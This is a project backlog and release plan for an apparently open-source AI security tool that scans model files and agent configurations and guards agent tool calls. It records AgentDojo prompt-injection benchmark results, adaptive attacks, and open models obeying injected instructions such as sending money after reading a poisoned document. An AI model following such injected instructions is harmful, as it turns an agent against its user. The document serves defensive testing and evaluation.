# Backlog: open items to address later

Defects found while building, with enough context to pick them up. Started
2026-12-03; rated and split by kind on 2026-12-17.

## Focus: four areas (2026-12-19)

The maintainer centred this backlog on 2026-12-19 on what Cigua is, or can
be, better at than the tools people already have, and on inventory, which
shows which models, servers and agents the other three have to cover.
Numbers marked *proposed* are targets the maintainer has not confirmed.

| Area | Where it stands | What "good" means here |
|---|---|---|
| **1. Scanning** of model files and agent tooling | On files Cigua was not developed on ([report](../bench/reports/2026-12-20-fresh-model-files.md)): 52 of 56 malicious model repositories caught (modelscan 55, picklescan 44, which reads pickles only), 44 of 44 where the attack is in a pickle (picklescan 44, modelscan 43), and 8 of 245 safe pickles flagged (the other two none). On the files it was fixed on: 111 of 111 malicious pickles, 1 of 230 safe files. The MCP and skill checks are measured beside other scanners ([configurations and skills](../bench/reports/2026-12-19-agent-config-comparison.md), [tool descriptions](../bench/reports/2026-12-19-mcp-tool-descriptions.md)) | At most 1 in 100 safe files fails, no attack lost, and the MCP and skill checks are measured beside another scanner |
| **2. Agent flow control**: rules on tool calls, whatever the model | In the model-free AgentDojo replay of 2026-12-19 no sensitive attacker call ran in any of the four arms (208 ran with no guard). With nobody to approve, 25 of 48 legitimate tasks finish in the default mode and 28 in `explained` mode. With an approver who is always right, 48 of 48. With live Claude models ([report](../bench/reports/2026-12-19-agentdojo-claude.md)): 22 to 25 of 48 with nobody to approve, 36 to 41 with somebody, 39 and 45 with no guard; the attacks did not work on them even without the guard | The same with live models, and at least 36 of 48 legitimate tasks finish with nobody to approve (*proposed*) |
| **3. One policy** from the laptop to the cluster | The CLI, the CI gate and the guard read the same `SecurityProfile` file. Since 2026-12-20 one test gives ten profiles to scan, CI, attest with admit, and the guard, and compares the answers; the differences that stay are in [one-policy.md](one-policy.md). Kyverno on a cluster is tested with one profile | One test does, and every difference between stages is either fixed or documented |
| **4. Inventory** of what a repository, a machine and a cluster use | Lists MCP servers, skills, model files and AI packages. On a small test application it names 0 of the 7 models the code and deployment files use, nor its vLLM and Ollama servers; since 2026-12-19 it says which files it did not read | Every AI asset a repository names in text is listed with its file, or the output says what was not read; at least 9 in 10 of a hand-made list on the 20 repositories already scanned (*proposed*) |

**What is worked.** Rows and features in these areas, in the order of the
release plans below. Outside them only a row rated high is taken, whatever
its area. Medium and low rows there wait, and no new feature starts.

**What is kept working, not grown:** the gateway, the runtime detectors and
the prompt-injection model, red teaming, the console, compliance, vendor
integrations and cloud posture. They get security fixes and dependency
updates, and their tests stay in CI. Cigua connects to the tools that lead
there and does not compete with them.

**Inventory stays narrow.** Repositories first, then the developer's machine,
then the cluster it already reads. More cloud services, Databricks and
Snowflake are not part of this focus: they need accounts to test against, and
products built for that are far ahead.

## First release (v0.1): must have

Rewritten on 2026-12-18 around reachable technical goals. **v0.1 is a tool,
not the platform:** the `cigua` CLI and the GitHub Action. They scan a
repository's model files, MCP configurations and agent skills, fail CI on
findings and upload the results to GitHub code scanning. Nothing is deployed.

**The rule for this list.** Every must-have is something the maintainer can
finish alone and prove with a command, a green run or a committed file. What
depends on other people (outside users, attention, contributors) is a launch
goal: it is worked after the tag and does not block it. The target is a tag
four to six weeks from this date. Tick an item in the change that finishes it.

**The freeze.** Until the tag, only rows in the scanning path are worked: the
pickle scanner, the agent-config scanner, the launch reader, the CLI, the
Action, the installer and the release workflow. Guard, broker, console,
detection-quality and model rows wait, whatever their severity; they are
stated as gaps of the preview.
B659 was the one exception: `cigua inventory` and `cigua bom` are in the
released command, so the note about what they do not read ships with it.

**What v0.1 leads with** (maintainer, 2026-12-19). Most of what Cigua does
is free elsewhere, so the release is presented around three claims, in this
order, and the rest stays out of the first screen of the README:

1. *The agent guard: rules, not a classifier that guesses.* The one place
   where free and paid tools are weak. It leads only if a live run shows the
   guard blocking attacks a model obeys ("A live run in which the guard
   blocks something", below); until then it is stated as a preview with the
   model-free replay as its evidence. The freeze above no longer holds for
   flow-control rows.
2. *One check for the whole AI project.* Model files, MCP configurations,
   agent skills and prompts in one pull-request check. Each piece is free
   elsewhere; the combination is not. Proof still owed: one repository with
   a bad pickle, a poisoned MCP configuration and a malicious skill caught
   in one run, and the MCP and skill checks compared with one other scanner.
3. *Scanning where hosted scanners cannot go:* private models, air-gapped
   machines, company registries. Proof still owed: the scan run with the
   network off, and against one private registry.

Confirmed by the maintainer on 2026-12-19: the guard leads only if the live
run shows it blocking something, and the tag may move later than the four
to six weeks above because of it. Whether trusted tool results are built
(step 4 of the approvals list) waits for that run and for the study of how
CaMeL and FIDES decide it.

**What the release publishes.** The CLI binaries, the installer, the Action
and the scanner plugins the CLI runs. The guard, operator, console and Helm
chart stay in the repository, labelled preview and built from source; they
are not release artifacts of v0.1 (maintainer to confirm).

**Must have** (each with its proof)

*1. The scanner is correct on what is known*

- [x] **No open row rated high in the scanning path.** B565 (a model file
  can supply the escape name to its own chat template) and B645 (an escape
  past 64 KiB of a GGUF template is not read) were closed on 2026-12-19,
  each with tests that fail before the fix and attacks that real Jinja runs.
- [x] **The scanner rows rated medium are closed:** B654, B641 and B642 on
  2026-12-19, B377, B415, B418 and B561 on 2026-12-18, each with its test.
- [x] **The fixtures can be redistributed.** Done on 2026-12-18: seven
  chat-template fixtures under the Llama and Gemma terms and a non-commercial
  licence were replaced by templates from Apache-2.0 and MIT repositories,
  listed in `plugins/README.md`. They remain in the history of the commits
  of 2026-12-18 from `83908307` on; whether to rewrite those before going public is on B287.

*2. It builds and passes everywhere it is tested*

- [x] **CI is green on GitHub for the commit that is tagged.** The billing
  block ended on 2026-12-18 and the first real run found four tests and
  three guide checks that passed only on the maintainer's machine; they are
  fixed. The performance gate, which had never passed on the runner, has
  limits measured there since 2026-12-19 (B657). First fully green commit:
  `5966bea8` on 2026-12-19; it has to hold again on the tagged commit. Proof: `ci`, `docs` and `shift-left self-test` all
  green on one commit of `main`.
- [x] **`make bench-gate` passes on main** (B615, closed on 2026-12-18).
- [x] **No known vulnerability is reachable.** Go: done on 2026-12-18
  (Go 1.27.5 and patch updates; `govulncheck` reports none in both modules).
  Python and npm: audited on 2026-12-19; the SDKs, the plugins and the
  pinned scanners are clean. Two findings stay, neither in a release
  artifact: the console's type-check router (fixed only in a major Backstage
  does not accept) and three packages of the AgentDojo harness with no fixed
  version. Kubernetes 0.38 waits for a controller-runtime that builds with it.
  Proof: `make vuln` in CI, and a clean `uv audit` and `npm audit` on the SDKs.

*3. A release can be made and installed*

- [x] **One release dry run is clean** (B284):
  `gh workflow run release.yml --ref BRANCH -f tag=v0.1.0`. Done on
  2026-12-19: the first run found that the asr-extractor image did not
  build (fixed); the second, run 50546454493, is green: the check, the
  goreleaser snapshot with the archive check, and the seven images. A dry
  run holds no signing identity, so signing and the installer's
  verification (B125) are first proven by the pre-release tag in week 6.
- [ ] **A clean-machine install test, as a script.** In a fresh Linux
  container with nothing but `curl` and `cosign`: run the installer from the
  README, then `cigua scan` on a repository that is not this one, and get the
  documented exit codes. It replaces "someone else tries it" with a check
  that can be rerun. macOS and Windows are tried once by hand and the result
  is recorded. The script is `hack/e2e/clean-install.sh` (2026-12-19); its
  scan checks pass against a local build, and the install itself needs a
  public release. Proof: the script's run against the first pre-release tag.
- [ ] **The Action works from another repository.** A second repository of
  the maintainer's uses the Action at the release ref, fails on a planted
  finding and uploads SARIF. Proof: that repository's run.

*4. The numbers are measured on real files, at a size one person can triage*

- [x] **A scan of 20 public repositories** (2026-12-19,
  [report](../bench/reports/2026-12-19-twenty-repositories.md): all 20 pass
  after three false alarms were fixed, B658 among them) (was 50 to 100): about ten MCP
  server or agent-skill repositories and ten Hugging Face models with
  published chat templates, pinned by commit. Every finding is triaged.
  The bar: no false alarm rated high on a file a well-known publisher ships
  (B654 is one such case), and every false alarm found is fixed or filed.
  Proof: the list, the counts by detection id and the triage, committed
  under `bench/reports/`.
- [x] **Detection and false alarms are measured on files from outside the
  repository, beside two other scanners** (2026-12-19,
  [report](../bench/reports/2026-12-19-outside-files.md)): 17 of 17
  malicious pickles published on Hugging Face and 94 of 94 of picklescan's
  own attack files are caught; 5 of 230 safe files from popular models fail
  the gate.

Added on 2026-12-19 from what that measurement showed. The release claims
"catches poisoned AI tooling the common scanners miss, without failing the
build on legitimate files", and each item below is a part of that claim
that is not yet shown.

- [ ] **At most 1 in 100 safe files fails the gate.** Not reached. On files
  Cigua was not developed on, 8 of 245 safe pickles (3.3%) and 14 of 58 safe GGUF
  files fail ([report](../bench/reports/2026-12-20-fresh-model-files.md),
  2026-12-20). B663 and B665, the causes in the pickles, are closed. Close
  B664, then measure on safe files not used before. On 2026-12-19 it looked done, on the files the fixes were made for:
  1 of 230 (0.4%), the file picklescan and modelscan flag too. The scanner
  follows `torch.storage._load_from_bytes` into a bytes literal and reads
  it as `torch.load` does; it stays critical on anything it cannot follow.
  No attack is lost in the three outside sets (117 of 117 pickle attacks).
  A second reader looked for bypasses and found none that works alone;
  the two weaknesses it named were closed (see the report).
- [x] **A malicious set large enough to quote.** Done on 2026-12-20 with 56
  model repositories (66 files) of the MalHug study, scored once with a frozen
  scanner: 52 caught, modelscan 55, picklescan 44; where the attack is in a
  pickle 44 of 44, modelscan 43, picklescan 44; every miss named
  ([report](../bench/reports/2026-12-20-fresh-model-files.md)). Fewer than the
  100 files first asked for: that is all the study's table names in archives of
  50 MB or less. The four misses had one cause, B662, closed the same day.
- [ ] **The MCP and skill checks are compared with one other scanner.**
  Half of what v0.1 scans has no comparison at all. Run one open-source MCP
  scanner beside Cigua on the configurations of the 20-repository scan and
  on the corpus' MCP samples. Proof: a table in `bench/reports/`, with what
  Cigua misses fixed or stated. Configurations and skills done on
  2026-12-19 ([report](../bench/reports/2026-12-19-agent-config-comparison.md)):
  12 of 13 risky configurations with no false alarm, and 5 of 24 malicious
  skills against 21 for Cisco's skill-scanner, with the reasons stated.
  Tool descriptions done the same day
  ([report](../bench/reports/2026-12-19-mcp-tool-descriptions.md)): 72% of a
  public benchmark's poisoned servers at 98% precision against 63% for
  Cisco's rules, and 3 of 49 freely worded attacks against 1. Open
  after this: the skill check has no data-flow analysis; running Cisco's
  skill-scanner as a plugin beside Cigua's rules is the way the project's
  design answers that (integrate, do not rewrite).
- [x] **The two format gaps are decided.** Done on 2026-12-19, a third
  way: the scanner reports a TensorFlow graph that holds `WriteFile` (high)
  or `ReadFile` (medium), found by name, with no new dependency, so the
  SavedModel attack in the outside set is caught (5 of 6 in other formats).
  The rest of a graph is not read, and the modelscan plugin stays the
  fuller check. A backdoor in a model graph stays a stated limit.

- [x] **The inventory says what it did not read** (B659, 2026-12-19): a note
  on stderr and an AI-BOM that names what was not read. Proof:
  `TestInventoryNamesTheFilesItDidNotRead`, and guide 6 checks both.

*5. The first page is true*

- [x] **The README leads with the one use case** (2026-12-19; the install
  command names v0.1.0 and says to build from source until the tag) and the five-minute path,
  says scanning and the CI gate are the release and the rest is a preview
  built from source, and lists what v0.1 ships without (below). Proof: every
  command in that path is one the clean-machine script runs.
- [x] **CONTRIBUTING points at the plugin guides,** (2026-12-19) and the issue and pull
  request templates exist.

*6. The tag*

- [ ] **The repository is public and the tag is cut:** the version, release
  notes taken from the [changelog](../CHANGELOG.md), and the Action
  published. The installer fetches release assets, so outside users cannot
  install from a private repository; the conditions are on B287.

**Order**

| Weeks | Work |
|---|---|
| 1 | Done on 2026-12-19: CI green on GitHub; B565, B645, B654, B641, B642 and B657 closed |
| 2 | Python and npm updates. The release dry run until clean |
| 3 | The clean-machine install script; the Action from a second repository |
| 4 | Done on 2026-12-19: the 20-repository scan, the outside-files comparison, scanner fixes, README and templates |
| 5 | The inner-pickle read (audited); the larger malicious set; the MCP scanner comparison; the SavedModel decision |
| 6 | Public, a pre-release tag, the install script and the Action against it, then the tag |
| 7 | Slack for what weeks 5 and 6 uncover |

**Launch goals** (after the tag; none blocks it, because none can be finished
alone)

- [ ] Three to five people outside the project use it on their own
  repository, and what stopped them is fixed.
- [ ] The scan grows to 50 to 100 repositories and its results are published
  as the launch write-up.
- [ ] Ten to fifteen starter issues, each self-contained (one scanner rule,
  one posture rule, one alert channel), labelled `good first issue`, with the
  file to start in and the test to copy.
- [ ] A second maintainer, ideally from a project Cigua wraps (B287).

**The release after v0.1: flow control proven, and an inventory that can be
trusted.** They touch different code, so they can be worked side by side.

*Agent flow control* (stopping a hijacked agent by rule is where a small
project can be ahead of classifier-only products)

**The focus** (*proposed* on 2026-12-19, for the maintainer to confirm):
flow control for the agent you already have, with no agent rebuilt and no
policy written by hand. Holding a call by where its values came from is a
known idea: CaMeL, Progent, FIDES and AgentArmor do it in research, and
Microsoft's Agent Governance Toolkit checks rules on MCP calls. CaMeL
needs the agent rebuilt around its interpreter, Progent's rules are
written for each task, and every one of them starts with someone classing
the tools. Cigua already sits in front of any model as a proxy, and its
scanner and inventory already read the MCP servers and tools a repository
or a machine uses. Joining the two is what no other project found has:
`cigua` proposes the tool classes from what it scanned, a person reviews
them, and the guard enforces them. The items below marked *focus* serve
this; a result on AgentDojo proves the guard, and this is what makes it
usable.

- [ ] **Tool classes proposed from the scan** (*focus*). From the MCP
  servers and tool definitions the inventory lists, `cigua` writes a draft
  `AgentPolicy`: each tool read, write, privileged or egress, with the
  reason, and anything it cannot class as privileged. Proof: the draft for
  the four AgentDojo suites beside the hand-written table in
  `hack/eval/agentdojo/policies/`, every difference listed, and the replay
  run on the draft with no sensitive attacker call.

- [x] **The Slack "successes" are explained.** AgentDojo counts 6 of 152
  attacks as succeeded, all of them Slack `injection_task_5`, because it
  scores the calls the model asked for; the guard held them and none ran
  (`hack/eval/agentdojo/README.md`). A published number has to show both
  counts.
- [x] **The baseline is current** (2026-12-19, B471): no sensitive attacker
  call runs in the default mode either; it was 20 before B141.
- [ ] **More legitimate tasks finish with nobody to approve:** 25 of 48
  today, at least 36 (*proposed*), Slack first. Proof: `make agentdojo-gate`
  on the dev split, still with no sensitive attacker call. The 23 that fail
  were read one by one on 2026-12-19 (`hack/eval/agentdojo/README.md`): 3
  use only values the user gave, written another way (a date, an end
  time), and can pass with no loss; 20 take a value from a tool's output
  (the largest file, the IBAN in a bill, the URL in a message), which is
  what an attack does too. Reaching 36 therefore needs a decision the 3
  do not: a policy that names the tool results an operator trusts, or
  approvals that are quick to give. In this order:
  1. *What the user said in other words.* A date the user wrote out
     ("January 11th 2025") explains `2025-01-11`, and a start time with a
     length ("at 12:00 for one hour") explains the end time. No attacker
     value passes, since both come from the user's text. Done on
     2026-12-19 (ADR-0016 amendment 8): in explained mode 27 of 48 finish
     (was 25), with attacks unchanged. The default taint mode is unchanged
     at 25, because there the same values are held as repeated by a tool
     result, which is step 2; and the third task (an invitation to an
     address the user gave) is held by the egress allowlist.
     *A destination the user named* is not off the allowlist: done on
     2026-12-19 (ADR-0016 amendment 9), 28 of 48 in explained mode.
  2. *What the user typed wins,* as a policy setting: a value the user
     gave is not held because a tool result repeats it (a hotel the user
     named that a review page names too). **Skipped** on 2026-12-19: in
     the live runs almost every hold is on a value that came from tool
     output, so it would trade safety for one or two tasks.
  3. *Fewer approvals for a task.* The replay asks 34 times over 20 tasks.
     Approving a whole task at the first hold would let anything through
     afterwards, the injection's calls included, so that is not built. To
     design: an approval that covers a value for the session (this
     recipient, this link), so the same value is asked once. It does not
     change the count with nobody to approve; it cuts how often a person
     is asked. Built after the weaker-model run below shows the guard
     blocks something.
  4. *Tool results the operator trusts,* named in the policy (the ids in
     the company's own file listing, say). It lets attacks of the same
     shape through, so it is decided after the live-model results. The
     narrow form to decide first: ids from the user's own drive and
     calendar listings (about 5 tasks). Links and recipients read from
     messages (about 10 tasks, all Slack) stay held, since that is how
     an attack arrives.
- [ ] **Rules beside a detector, under adaptive attacks** (worked first;
  it decides whether the guard leads v0.1). The paid and free guards are
  mostly detectors, and a 2026 paper reports that adaptive attacks get past
  nearly all the defences it tried. The result to aim for: on a model that
  obeys attacks, the detector's count of sensitive attacker calls rises
  under the adaptive attacks and the rules' count stays at zero. In order:
  1. The open-model run below on the whole dev split, arms C0, C2 and C2e.
  2. A detector on the same tasks: AgentDojo's `transformers_pi_detector`
     arm (needs torch, B143) and Cigua's detector arm C1.
  3. The eleven adaptive attacks of the harness against no defence, the
     detector and the rules.
  4. A second open model.
  5. The setup in front of an existing agent, timed.
  Proof: one table in `bench/reports/`, three columns on the same tasks,
  with every attack that got past the rules listed.
- [ ] **Legitimate tasks finished, beside CaMeL on the same terms.** CaMeL
  reports 77% of AgentDojo tasks with its defence (84% without); Cigua's 28
  of 48 is half the benchmark in a worst-case replay, so the gap is not
  known yet. In order: (1) one run on CaMeL's terms, whole benchmark and
  the same model; (2) *who and what apart:* when the user named the
  destination, the content may come from a tool result; (3) *readers,* as
  CaMeL has them: a destination read from tool data passes when that party
  can already see the data (the sender of the message answered, the people
  already on the file); (4) ids from the user's own listings pass for
  reading and are held for deleting or cancelling, which is CaMeL's rule
  and replaces the wider form of step 4 above; (5) the approval that covers
  a value for the session, for what is left. Each step is kept only if
  more tasks finish and no sensitive attacker call runs. No target is
  promised: the Slack tasks whose link comes from a message stay held.
- [ ] **A live run in which the guard blocks something.** On 2026-12-19
  Haiku 5.5 and Sonnet 5.5 refused the attacks with no guard (9 or 10 of
  222 counted as succeeded in every arm, the guarded ones included; no
  sensitive attacker call ran), so the live runs show the guard's cost
  (about 22 of 48 legitimate tasks finish, against 39 and 45) and no
  benefit. Eleven adaptive attacks against Haiku with no guard did no
  better. Run a model that obeys the attacks (a small open model through
  AgentDojo's `local` provider) with no guard and with the guard. Proof:
  sensitive attacker calls that ran, per arm, in the report. If the bare
  model obeys and the guard brings the count to zero, that is the result
  to publish; if not, the claim stays the model-free replay (208 to 0),
  stated as protection that does not depend on the model.
  First result, 2026-12-20, not yet in a report: Qwen 2.5 7B (Ollama, dev
  split, banking and Slack, 52 attack pairs, 20 rounds a task at most, one
  run): with no guard 12 attacks succeed and 18 sensitive attacker calls
  run; with the guard none runs in either match mode (2 and 1 are still
  scored, for calls the model asked for and the guard held, or for text).
  The user's task finishes under attack in 17, 16 and 16 of 52. On the 140
  workspace pairs the model obeyed no attack. Llama 3.1 8B was tried first
  and dropped: it repeated one call and never reached the injection.

**The evaluation track: what is run where, and in what order** (maintainer,
2026-12-20). The aim is the best proof one maintainer can give: rules
written before results, costs and failures beside wins, the same inputs
for every tool, and somebody else's name on a reproduction. It may take
longer than the v0.1 target.

*On the maintainer's machine first, at no cost* (Qwen 2.5 7B; one to two
days of machine time, then the fixes):

1. The queued runs: five adaptive attacks with and without the guard, the
   standard attack a second time, the guard with the `informed` approver,
   workspace and travel in every arm.
2. Whatever those runs expose is fixed, so rented hours are not spent on a
   guard about to change.
3. A second small model of another family on the standard attack.
4. The detector arm on the same tasks (AgentDojo's
   `transformers_pi_detector` and Cigua's C1), with the ordinary tasks
   beside the attacks.
5. The commands of these runs in the repository beside the harness: the
   20-round limit, the answer-length cap, the model tags.
6. A ten-minute dry run of the rented-machine scripts against the local
   model.

*Then one rented GPU, about 20 US dollars.* A 48 GB card and a 32B model
of the same family (about 0.40 to 0.60 dollars an hour, 10 to 20 hours;
the prices are from pages that disagree, to check on the day). The model
is served on the rented machine on its loopback address and the harness
stays on the laptop behind an SSH tunnel, so no code, key or policy
leaves it; the weights are pinned by revision. Rent when the guard has
stopped changing, the scripts have run end to end locally, and half a day
is free to watch the start and stop the machine at the end. In one
session: the standard attack and ordinary tasks on the 32B model, then
all eleven adaptive attacks. If in the first hour the model refuses every
attack, stop: that run cannot show what the guard blocks. A 70B model on
an 80 GB card (25 to 60 dollars) only if the 32B result is worth it.

*Last, once:* the test split, on the final guard, after the protocol is
frozen with a reviewer from outside.

*Also in this track,* each under its own item: a detector and one or two
paid guards with a free tier on the same tasks, where their terms allow
publishing; one run on CaMeL's terms; a second benchmark; fresh sealed
samples for the model scanner after B664, and for skills and MCP
configurations, whose present scores are tuned; Cisco's skill-scanner run
as a plugin; the scoring flaw of AgentDojo and the scanner bypasses
reported upstream; one person outside who reruns a table.
- [ ] **Live models.** At least two, on the test split after the freeze the
  [protocol](../hack/eval/agentdojo/PREREGISTRATION.md) asks for, beside the
  published numbers of other defences. It needs model keys and a second
  reviewer of the tool classes. Proof: a report in `bench/reports/`.
- [ ] **Shell tool calls:** B643 (attack commands that now pass) and B644
  (ordinary pipelines that are blocked).

Added on 2026-12-19: what turns a good result into something people use. A
benchmark number makes people look; setup time and blocked work decide
whether they stay.

- [ ] **The result is fit to publish.** Sensitive attacker calls that ran
  at or near zero on models from at least two providers; legitimate tasks
  finished beside what other defences publish for the same models (their
  present numbers are not yet looked up); the adaptive attacks of the
  harness run and reported, those that got through included; the test
  split run once after the freeze. Proof: the report in `bench/reports/`
  with commands, pins, cost and every failure.
- [ ] **v0.1 is out before the result is announced,** so a reader has
  something to install.
- [ ] **In front of an existing agent in ten minutes** (*focus*). A quick start that
  puts the guard before one common agent framework, timed on a clean
  machine. Proof: the guide and the timing.
- [ ] **One command puts the guard in front of the agent,** and one takes
  it out, for the common coding assistants and agent frameworks. Proof: the
  commands, each with a test on a copy of the tool's own configuration.
- [ ] **A new install watches before it blocks.** The first policy `cigua`
  writes is in `monitor` mode and says how to switch. Proof: its test.
- [ ] **Ready-made policies** (*focus*). Tool classes for the tools of the common
  agent frameworks and MCP servers, so nobody starts by classing each tool
  by hand. Proof: the policies, each with a test.
- [ ] **An approval that is quick to give:** the prompt shows the value,
  where it came from and why it was held. Proof: a recording of one
  approval, and the time it took.
- [ ] **A two-minute recording:** an agent reads a poisoned document, tries
  to send money, and the call is held with its reason.
- [ ] **One post, one claim, one table,** leading with what the guard does
  not do and linking the report; sent to the AgentDojo maintainers, who
  list defences, and to the OWASP GenAI and MCP security groups.
- [ ] **Reproduced by someone else.** The AgentDojo maintainers or another
  outside party run the report's commands and get its numbers.
- [ ] **Compared in the same setup.** Progent and CaMeL, where their code
  is public and runs, on the same models, split and attacks as Cigua, the
  adaptive attacks included. Published numbers come from different models
  and attacks and cannot stand beside Cigua's (one paper finds both lose 67
  to 85 points of usefulness in its setup; CaMeL's authors report 77% of
  tasks solved). Proof: one table in the report, with what was changed in
  each tool to run it, or the reason one could not be run.

*Inventory*

- [ ] **Measured first.** The AI assets of the 20 scanned repositories are
  listed by hand, then `cigua inventory` and Cisco AI BOM, whose output Cigua
  already reads, run on the same trees. Proof: a table in `bench/reports/`
  with what each missed.
- [ ] **The models a repository names** are listed, by Cigua's own reader or
  by running Cisco AI BOM as a plugin; the measurement decides which
  (roadmap row B660, with B516 for `hf://` references).
- [ ] **The developer's machine:** the MCP servers and agents configured for
  the common coding assistants, checked against an allowlist (roadmap row
  B628).

*One policy*

- [x] **One profile, every stage** (2026-12-20). Ten profiles and the same
  planted content go through `cigua scan`, `cigua ci`, `attest scan` with
  `admit`, and the guard (`TestOneProfileEveryStage`). It found that the file
  gate ignored the profile's detection rules, fixed in ADR-0075.
  [one-policy.md](one-policy.md) lists what differs on purpose.
- [ ] The same ten profiles on a kind cluster, through Kyverno
  (`hack/e2e/phase3-admission.sh` runs one).
- [ ] Admission reports whether Kyverno enforces it, on 1.20 (B447).

**After the first tag, as upkeep**

- [ ] The upgrade e2e runs from a release (B38).
- [ ] The published builtins-seed scorecards are refreshed (B420).

**Waiting, outside the focus:** B648 and B653, the prompt-injection model and
the live vendor tests ([plan](live-testing-and-training.md)).

**v0.1 ships without** (none of these blocks a scanning release, and each
stays stated in the README until it is done)

- The runtime guard, the operator, the console and the chart as release
  artifacts: they are a preview, built from source. 25 blocked rows wait on
  an end-to-end run on a cluster.
- Any run against a live vendor: SIEM pipelines, cloud guardrails and cloud
  posture are tested against fakes (B30, B32, B353).
- The prompt-injection model: not published, and its false-positive target
  cannot be tested until the benign suite is larger (roadmap row B632).
- External review: no audit, OpenSSF Scorecard or second maintainer until
  the repository is public (B287, B288).
- The later decision rows (B356, B535, B543, B140) and console/policy
  lifecycle work (roadmap rows B618 to B624 and B638 to B640): guided policy
  authoring, preview, behavior scenarios, safe provenance, and rollout status.

## How this list works

**What goes where.** The tables by area hold defects that code, tests and
docs alone can fix. [Blocked rows](#blocked-rows-not-counted) need a cluster,
an account, model weights, a Bench run, a release or a person. Choices are
under [Open decisions](#open-decisions-2026-12-07). Features are in the
[roadmap](roadmap.md#feature-backlog).

**What gets in.** A new row needs a concrete failure scenario (who does what,
and what goes wrong) and a severity of high or medium. Anything smaller is
fixed in the change that found it, or dropped. The low rows below predate
this rule.

**Fix the class, not the row.** When the same defect exists in the other
direction, another caller or another plugin, and it sits in the same files or
packages, the same change fixes it. It does not become a new row.

| Severity | Meaning |
|---|---|
| high | An attacker gets past or turns off a control, crosses a tenant or privilege boundary, or reads data, in a default or documented production setup; or a control is silently absent or reported as done when it is not |
| medium | The same behind a less common setting, or with another control still in the way; a wrong report that misleads an operator; a shipped feature that fails; a broken release or CI run |
| low | No effect on protection, availability or what an operator believes: tests, docs, speed, tidiness |

Ratings are a first pass from each row's text, not a new look at the code.
Correct one when you work on it.

**What to watch.** The number of open high rows, not the total:
`go run ./hack/backlog stats`. Blocked rows and decisions are on hold and
counted apart.

**Reading rows.** `go run ./hack/backlog show B414 B416` prints rows, and
`batch 1` the next four of a batch, high first. `make ci` runs `check`,
which fails on a row that breaks these rules: an unrated row, an id used
twice, a new row rated low, or a batch that names a closed row.

**Closing.** A row closes when it is fixed, or as "won't fix" with a one-line
reason. Both go in a "Closed on" paragraph below.

**Who fixes what.** A prompt with a high row runs on the strongest model,
for the fix as well as the audit: the audits of 2026-12-11 and 2026-12-17
each found a fix that worked on the normal path and opened a hole on a
hostile one (a delete by name on a case-insensitive disk, a redirect that
carried a token, a stream that went out unredacted). Medium and low rows
run on the cheaper model. Every batch is audited on the strongest model
before it is merged.

**Keeping a session on its rows.** One row, one commit, made as soon as its
tests pass, so progress shows in `git log` while the session runs. A fix
session opens the files its prompt names and writes its first failing test
before it reads further. An audit fixes what the audited commits introduced
or left in their own class; a change that needs more than three files those
commits did not touch is reported, not made. Neither refactors code a fix
does not need.

**Medium and low rows go in larger batches.** A prompt with no high row takes
six rows (`go run ./hack/backlog batch <n> 6`), all in one area of the code,
and low rows of that area ride along with its medium ones. Before a batch is
started each row is sorted: one that code can close goes in; one that waits
on a choice gets the choice made in the prompt, from the catalog, an ADR or
the maintainer; one that needs a cluster, an account, a Bench run or a
document that is not in the repository goes to the blocked rows at once, not
through a fix session that can only leave it open.

**Testing a change.** A session runs `make test-changed`, not `make ci`: it
vets, tests and lints the packages the change touches and every package that
depends on them, and runs the check that owns each changed path outside Go
(chart scripts, policy tests, the Python suites, this file's check). The
whole suite runs in CI on every push, and here before a push.

**Batches**, three or four rows per prompt with a high row, six without. The
first four are the [focus](#focus-four-areas-2026-12-19):

1. Scanning: B664, B378, B514.
2. Agent flow control: B643, B644.
3. One policy: B447.
4. Inventory: B661, B379.

Outside the focus, taken only for a high row (none is open there):

5. Guard and detection quality: B653, B656, B11, B421, B436, B497.
6. Findings, release and CI: B540, B429, B443, B556.
7. Kubernetes and operations: B349, B368.
8. Docs and tests: B528, B412, B433, B446, B520, B521, B538.
9. Console: B382, B451, B344, B315, B326.

## Code review cross-check (2026-12-18)

Static review of the open rows against the current code. This records where the
gap appears and flags rows whose implementation may have caught up; it does not
close a row or replace its failure scenario and next step. No tests were run
for this review. `go run ./hack/backlog stats` reports 1 high, 15 medium and
22 low open rows; 13 `Area` and 73 `Needs` rows are held separately and are not
all code defects.

Since this review was written, the batch of 2026-12-18 closed B415, B418,
B561, B625, B626, B549, B615, B616 and B617 (see the closed paragraphs below);
their entries here describe the code before those fixes. B377 is closed too,
and B565 is narrowed to one route (see its row).

### High and medium rows

- **B565** — [`scanner.py`](../plugins/pickle-scanner/scanner.py#L520): The evaluator folds many literal Jinja constructs, but an unmodeled computed value becomes unknown and can pass without CG-SC-001. Track values derived from literals separately from context values, then fail closed at dangerous sinks while preserving benign context subscripts.
- **B377** — [`scanner.py`](../plugins/pickle-scanner/scanner.py#L1580): Archive members recurse through `scan_bytes`, but safetensors header checking is separate from that path. Hidden archive members can escape the header check.
- **B415** — [`launch.go`](../core/app/launch.go#L672), [`pkgguard.go`](../core/app/pkgguard.go#L570): The runtime guard reads `argWith`; `Launch.Packages` does not. Static agent-config scanning and inventory can therefore miss `uvx --with`, `uv run --with` and create-command `-p` packages.
- **B418** — [`launch.go`](../core/app/launch.go#L340), [`pkgguard.go`](../core/app/pkgguard.go#L471): `--index` is recognized as a source in part of the parser but is still read as an install by the general command parser. This can name the index URL as a package and lose source context for following packages.
- **B561** — [`launch.go`](../core/app/launch.go#L70), [`shellwrites.go`](../core/app/shellwrites.go): Launch reading stops at 32 commands or four wrapper levels without reporting truncation, and misses shell branches, assignments and substitutions. The scanner can miss a launch and the inventory can appear complete when it is not.
- **B625** — [`api.go`](../adapters/inbound/httpapi/api.go#L101), [`policy.go`](../internal/wiring/policy.go#L447): Unauthenticated `/readyz` returns detailed readiness data that includes policy deployment and reload state. Limit readiness output and expose operational detail through authenticated status. O1 is still marked as a recommendation, although B625 describes the endpoint choice as decided; reconcile that decision state.
- **B626** — [`guard credentials.go`](../adapters/inbound/guard/credentials.go#L62), [`core credentials.go`](../core/app/credentials.go#L62): Sessionless requests use each request ID as the cache task key, so each request misses the cache and can exhaust the broker's mint rate limit. Use a stable sessionless key while continuing to check each grant.
- **B447** — [`scanpolicy.go`](../adapters/inbound/k8s/scanpolicy.go#L99), [`phase3-admission.sh`](../hack/e2e/phase3-admission.sh): The code already reads Kyverno's `status.conditionStatus.ready`, and e2e waits on it. The remaining check appears narrower: assert the generated `KyvernoReady` reason, then reassess whether this row can close.
